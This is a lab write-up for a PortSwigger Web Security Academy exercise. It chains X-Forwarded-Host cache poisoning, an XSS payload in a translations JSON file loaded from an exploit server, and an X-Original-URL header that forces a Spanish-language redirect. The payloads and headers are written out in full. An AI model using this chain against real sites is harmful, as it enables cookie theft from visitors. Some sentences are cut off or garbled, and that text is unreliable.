---
title: "Combination of Web Vulnerabilities Cache Poisoning | PortSwigger"
description: >-
  Combination of Web Vulnerabilities Cache Poisoning notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: face-woozy
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Combination of Web Vulnerabilities Cache Poisoning

### Combining Web Cache Poisoning Vulnerabilities

{% embed URL="https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-combining-vulnerabilities" %}

We must **poison the cache of the home page** with a version that runs **`alert(document.cookie)`** in the visitor's browser. The victim passes on `/` about **every minute** and **the victim's language is English (`lang=en` cookie)**.

<figure><img src="../../.gitbook/assets/{0F619775-E191-4BEB-8BFF-7B48089C287E}.png" alt=""><figcaption></figcaption></figure>

### (1) Point of Entry: Client-side Translation Functionality

On the homepage, we observe:

* A `lang` cookie (for example, `lang=es`) + `session=...`
* A translation script: **`/resources/js/translations.js`**

{% code overflow="wrap" %}
```http
Cookie: lang=es; session=3AJsSQlcvMWoyYAD7DAbxUISdsu1rIFg
```
{% endcode %}

```javascript
function initTranslations(jsonUrl)
{
    const lang = document.cookie.split(';')
        .map(c => c.trim().split('='))
        .filter(p => p[0] === 'lang')
        .map(p => p[1])
        .find(() => true);

    const translate = (dict, el) => {
        for (const k in dict) {
            if (el.innerHTML === k) {
                el.innerHTML = dict[k];
            } else {
                el.childNodes.forEach(el_ => translate(dict, el_));
            }
        }
    }

    fetch(jsonUrl)
        .then(r => r.json())
        .then(j => {
            const select = document.getElementById('lang-select');
            if (select) {
                for (const code in j) {
                    const name = j[code].name;
                    const el = document.createElement("option");
                    el.setAttribute("value", code);
                    el.innerText = name;
                    select.appendChild(el);
                    if (code === lang) {
                        select.selectedIndex = select.childElementCount - 1;
                    }
                }
            }

            lang in j && lang.toLowerCase() !== 'en' && j[lang].translations && translate(j[lang].translations, document.getElementsByClassName('maincontainer')[0]);
        });
}
```

This script reads `lang` from cookies, then makes a `fetch()` to a JSON:

```json
{
    "en": {
        "name": "English"
    },
    "es": {
        "name": "Spanish",
        "translations": {
            "Return to list": "Volver a la lista",
            "View details": "Ver detailes",
            "Description:": "Description:"
        }
    },
    "cn": {
        "name": "中文",
        "translations": {
            "Return to list": "返回清單",
            "View details": "查看詳情",
            "Description:": "描述:"
        }
    },
    "ar": {
        "name": "عربى",
        "translations": {
            "Return to list": "العودة إلى القائمة",
            "View details": "عرض التفاصيل",
            "Description:": "وصف:"
        }
    },
    "en-gb": {
        "name": "Proper English",
        "translations": {
            "Return to list": "From whence you came",
            "View details": "Do me the honour of elaborating",
            "Description:": "Pontifications on the subject matter:"
        }
    },
    "ml": {
        "name": "മലയാളം",
        "translations": {
            "Return to list": "ലിസ്റ്റിലേക്ക് മടങ്ങുക",
            "View details": "വിശദാംശങ്ങൾ കാണുക",
            "Description:": "വിവരണം:"
        }
    },
    "hb": {
        "name": "עברית",
        "translations": {
            "Return to list": "חזור לרשימה",
            "View details": "הצג פרטים",
            "Description:": "תיאור:"
        }
    },
    "zl": {
        "name": "Ẕ̻͕̿̊ͤ̍ͅa͙l̗ͧg̮̤̰̘͇ȍ͇͕̳̙͙͉́̅̋̌̅",
        "translations": {
            "Return to list": "Re̹̰̘͉̹̪ͅt̬̫̜ȕͩ͒ͥͥr̃̉͒n ̎͂t͎͖̽͋o͖̟͚͙̲͐ͤͫ̎̓ ̼̟͈̭͉͎̂ͯ̔ͤͤ̏͐ͅliͤ͑ͧ̆̐̈̀sṭ̠̮̰͍̙͒̔͆̈ͤ̅",
            "View details": "V̖̮͙ͅi͇e͙̦w̭̣̫͇̦̬̰ ̓͑̓ͯ̔d͍͂e͚̮͖͍͖̠͙ͮͭ̉ͦ̏͌̆t̙͎̺͉a̳̖͔̱͉̱͑̆̌̃͊ͬi̯͚͙̼̹̮l̖͎͛̈́͒ͅs̒̒ͤ̽̒̀",
            "Description:": "D̳͔e̝ͩ̐ͅsc̗̱̼̤̬̎̓ͪͣͭ̐ͅr̪̝͖̙̱̄̓͌̓̚ip̭̦̭̰̻ͣ̓̽ͨ̚ț̤̝̻i̹̱̟̞͕̓̓ͬ̓ͬ̆ͅon̠͚͕̈́̋̓:"
        }
    },
    "fn": {
        "name": "Suomalainen",
        "translations": {
            "Return to list": "Palaa luetteloon",
            "View details": "View details",
            "Description:": "Kuvaus:"
        }
    },
    "hw": {
        "name": "Ōlelo Hawaiʻi",
        "translations": {
            "Return to list": "Hoʻi i ka papa inoa",
            "View details": "E nānā i nā kikoʻī",
            "Description:": "ʻO keʻano:"
        }
    },
    "mm": {
        "name": "ဗမာ",
        "translations": {
            "Return to list": "စာရင်းသို့ပြန်သွားသည်",
            "View details": "အသေးစိတ်ကြည့်ရန်",
            "Description:": "ဖော်ပြချက်:"
        }
    }
}
```

And `data.host` comes from an inline block on home:

```http
<script>
     data = {"host":"0acc008b046bd245809803b8002b0061.web-security-academy.net","path":"/"}
</script>
```

Then the script applies the translations by replacing text via `innerHTML`, which is important because it can turn a translation into ** HTML injection** if you control the JSON.

### Vulnerability #1: Host Manipulation via `X-Forwarded-Host`

Adding the following HTTP header

```http
X-Forwarded-Host: test.com
```

we find that the value is reflected in `data.host`.

<figure><img src="../../.gitbook/assets/{8738A7F4-EB84-4AE4-BD88-1764A553A590}.png" alt=""><figcaption></figcaption></figure>

```javascript
<script>
    initTranslations('//' + data.host + '/resources/json/translations.json');
</script>
```

<figure><img src="../../.gitbook/assets/{107B9E1A-1046-4CDC-865C-95A76B09CAC8}.png" alt=""><figcaption></figcaption></figure>

So we can force the browser to load the file:

```bash
/resources/json/translations.json
```

### 3. Vulnerability #2: XSS via JSON Translation File

We host on the exploit serve a fake `translations.json` containing an XSS injection in a translation, for example:

```json
{
    "en": {
        "name": "English"
    },
    "es": {
        "name": "Spanish",
        "translations": {
            "Return to list": "Hola",
            "View details": "></a><img src=0 onerror=alert(document.cookie)>",
            "Description:": "Description:"
        }
    }
}
```

<figure><img src="../../.gitbook/assets/{445D19C6-63AA-4054-9F8A-8EF4502C0E23}.png" alt=""><figcaption></figcaption></figure>

We then use:

```http
X-Forwarded-Host: exploit-0a19004104f2d29e80b40256011c00b0.exploit-server.net/
```

The home page, served from the cache, will now point to our malicious JSON file.

The content of the translation is therefore interpreted as HTML, which allows the execution of the injected JavaScript.

<figure><img src="../../.gitbook/assets/{6925B92C-AD18-401B-AC72-DA0538F6357A}.png" alt=""><figcaption></figcaption></figure>

### 4. Limitation: the Victim Uses English

The translation script only executes if:

* `lang !== 'en'`

The victim initially `lang=en`. /
Even if we control the JSON file, **l

We must therefore **strengthen the passage in Spanish**.

### 5. Vulnerability #3: Force Language Change via `X-Original-URL`

<figure><img src="../../.gitbook/assets/{21D57C8C-9241-4DB7-993C-5E7CE7818875}.png" alt=""><figcaption></figcaption></figure>

Using Param Miner, we identify the vulnerable header:

```http
X-Original-Url: /test
```

We send another query to `/` with:

* `X-Original-URL: /test` → `404 Not Found`

<figure><img src="../../.gitbook/assets/{6273E951-346B-4585-8BC2-6732D2C9A311}.png" alt=""><figcaption></figcaption></figure>

The cache serves an answer that defines `lang=es` for visitors.

```http
X-Original-Url: /setlang/es
```

`X-Original-URL: /setlang/es` → `302 Found`

This road:

* Sets the `lang=es` cookie
* Then go back to the home page

<figure><img src="../../.gitbook/assets/{B0586630-FB00-4ABE-A0A2-7465B2093BC5}.png" alt=""><figcaption></figcaption></figure>

#### Execution of the Payload in the Victim

1. Victim visits `/`
2. `lang` cookie goes to `es`
3. The page reloads the `translations.json` file from our exploit server
4. The malicious translation is injected into the DOM
5. The browser executes:

<figure><img src="../../.gitbook/assets/{67B0120B-1D1F-4ACF-87A8-D889A63AEE0C}.png" alt=""><figcaption></figcaption></figure>
